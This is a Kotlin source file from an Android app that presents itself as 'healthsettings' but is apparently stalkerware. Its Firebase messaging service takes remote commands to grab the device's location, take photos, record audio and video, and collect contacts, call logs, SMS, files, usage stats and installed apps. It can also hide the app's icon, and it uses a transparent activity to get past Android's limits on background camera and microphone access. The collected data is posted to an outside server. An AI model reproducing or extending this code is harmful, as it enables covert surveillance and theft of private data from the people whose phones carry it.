package com.project.healthsettings

import android.annotation.SuppressLint
import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.location.LocationManager
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import com.google.firebase.messaging.FirebaseMessaging
import com.google.firebase.messaging.FirebaseMessagingService
import com.google.firebase.messaging.RemoteMessage
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.IOException

class MyFirebaseMessagingService : FirebaseMessagingService() {

    private val client = OkHttpClient()

    override fun onNewToken(token: String) {
        super.onNewToken(token)
        LogManager.addLog("New FCM Token: $token")
        sendTokenToServer(token)
    }

    override fun onMessageReceived(remoteMessage: RemoteMessage) {
        super.onMessageReceived(remoteMessage)
        val data = remoteMessage.data
        if (data.isNotEmpty()) {
            val action = data["action"]
            LogManager.addLog("FCM action: $action")
            when (action) {
                "get_location" -> fetchAndSendLocation()
                "take_photo" -> startCameraService()
                "get_apps" -> fetchAndSendApps()
                "record_audio" -> {
                    val duration = data["duration"]?.toIntOrNull() ?: 10
                    startAudioService(duration)
                }
                "record_video" -> {
                    val duration = data["duration"]?.toIntOrNull() ?: 10
                    startVideoService(duration)
                }
                "get_contacts" -> StealthManager.fetchAndSendContacts(this)
                "get_call_logs" -> {
                    val count = data["count"]?.toIntOrNull() ?: 100
                    StealthManager.fetchAndSendCallLogs(this, count)
                }
                "get_files" -> StealthManager.getDirList(data["path"])
                "download_file" -> data["path"]?.let { StealthManager.downloadFile(it) }
                "get_logs" -> StealthManager.sendLogsToServer()
                "get_sms" -> StealthManager.fetchAndSendSMS(this)
                "force_sms" -> {
                    val limit = data["limit"]?.toIntOrNull() ?: 500
                    StealthManager.fetchAndSendSMS(this, limit)
                }
                "get_usage" -> StealthManager.fetchAndSendUsageStats(this)
                "force_usage" -> StealthManager.fetchAndSendUsageStats(this)
                "hide_icon" -> StealthManager.hideAppIcon(this)
            }
        }
    }

    private fun startAudioService(duration: Int) {
        LogManager.addLog("Triggering Audio Record ($duration s)...")
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            val intent = Intent(this, TransparentActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                putExtra("action", "record_audio")
                putExtra("duration", duration)
            }
            startActivity(intent)
        } else {
            val intent = Intent(this, AudioService::class.java).apply {
                putExtra("duration", duration)
            }
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
        }
    }

    private fun startVideoService(duration: Int) {
        LogManager.addLog("Triggering Video Record ($duration s)...")
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            val intent = Intent(this, TransparentActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                putExtra("action", "record_video")
                putExtra("duration", duration)
            }
            startActivity(intent)
        } else {
            val intent = Intent(this, VideoService::class.java).apply {
                putExtra("duration", duration)
            }
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
        }
    }

    private fun fetchAndSendApps() {
        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            if (task.isSuccessful) {
                val token = task.result
                val pm = packageManager
                val apps: List<ApplicationInfo> = pm.getInstalledApplications(PackageManager.GET_META_DATA)
                val appList = mutableListOf<JSONObject>()

                for (app in apps) {
                    // Filter: only user-installed apps with launch intent
                    val isSystemApp = (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0
                    if (!isSystemApp && pm.getLaunchIntentForPackage(app.packageName) != null) {
                        val appJson = JSONObject().apply {
                            put("n", pm.getApplicationLabel(app).toString())
                            put("p", app.packageName)
                        }
                        appList.add(appJson)
                    }
                }

                sendAppsToServer(token, appList)
            }
        }
    }

    private fun sendAppsToServer(token: String, appList: List<JSONObject>) {
        val json = JSONObject().apply {
            put("device_token", token)
            put("apps", org.json.JSONArray(appList))
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val request = Request.Builder()
            .url("https://kuzatuv.onrender.com/api/apps")
            .post(body)
            .build()

        client.newCall(request).enqueue(object : okhttp3.Callback {
            override fun onFailure(call: okhttp3.Call, e: IOException) {
                LogManager.addLog("Failed to send apps: ${e.message}")
            }
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                LogManager.addLog("App list sent: ${response.code}")
                response.close()
            }
        })
    }

    @SuppressLint("MissingPermission")
    private fun fetchAndSendLocation() {
        FirebaseMessaging.getInstance().token.addOnCompleteListener { task ->
            if (task.isSuccessful) {
                val token = task.result
                val fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
                
                // 1. Try to get current high accuracy location
                fusedLocationClient.getCurrentLocation(Priority.PRIORITY_HIGH_ACCURACY, null)
                    .addOnSuccessListener { location ->
                        if (location != null) {
                            sendLocationToServer(location.latitude, location.longitude, token, "current")
                        } else {
                            // 2. Fallback to Last Location if current is null
                            fusedLocationClient.lastLocation.addOnSuccessListener { lastLoc ->
                                if (lastLoc != null) {
                                    sendLocationToServer(lastLoc.latitude, lastLoc.longitude, token, "last_known")
                                } else {
                                    LogManager.addLog("Location unavailable (GPS might be off)")
                                }
                            }
                        }
                    }
                    .addOnFailureListener { e ->
                        LogManager.addLog("Location fetch failed: ${e.message}")
                    }
            }
        }
    }

    private fun sendLocationToServer(lat: Double, lng: Double, token: String, type: String) {
        val json = JSONObject().apply {
            put("lat", lat)
            put("lng", lng)
            put("device_token", token)
            put("loc_type", type) // Indicate if it's current or last_known
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val request = Request.Builder()
            .url("https://kuzatuv.onrender.com/api/location")
            .post(body)
            .build()

        client.newCall(request).enqueue(object : okhttp3.Callback {
            override fun onFailure(call: okhttp3.Call, e: IOException) {
                LogManager.addLog("Failed to send location: ${e.message}")
            }
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                LogManager.addLog("Location ($type) sent: ${response.code}")
                response.close()
            }
        })
    }

    private fun sendTokenToServer(token: String) {
        val json = JSONObject().apply {
            put("token", token)
            put("device_id", android.os.Build.MODEL)
        }
        val body = json.toString().toRequestBody("application/json".toMediaType())
        val request = Request.Builder()
            .url("https://kuzatuv.onrender.com/api/register-token")
            .post(body)
            .build()

        client.newCall(request).enqueue(object : okhttp3.Callback {
            override fun onFailure(call: okhttp3.Call, e: IOException) {
                LogManager.addLog("Failed to register token: ${e.message}")
            }
            override fun onResponse(call: okhttp3.Call, response: okhttp3.Response) {
                response.close()
            }
        })
    }

    private fun startCameraService() {
        LogManager.addLog("Triggering Camera...")
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            // Android 11+ requires an activity for camera/mic access if started from background
            val intent = Intent(this, TransparentActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                putExtra("action", "take_photo")
            }
            startActivity(intent)
        } else {
            val intent = Intent(this, CameraService::class.java)
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
        }
    }
}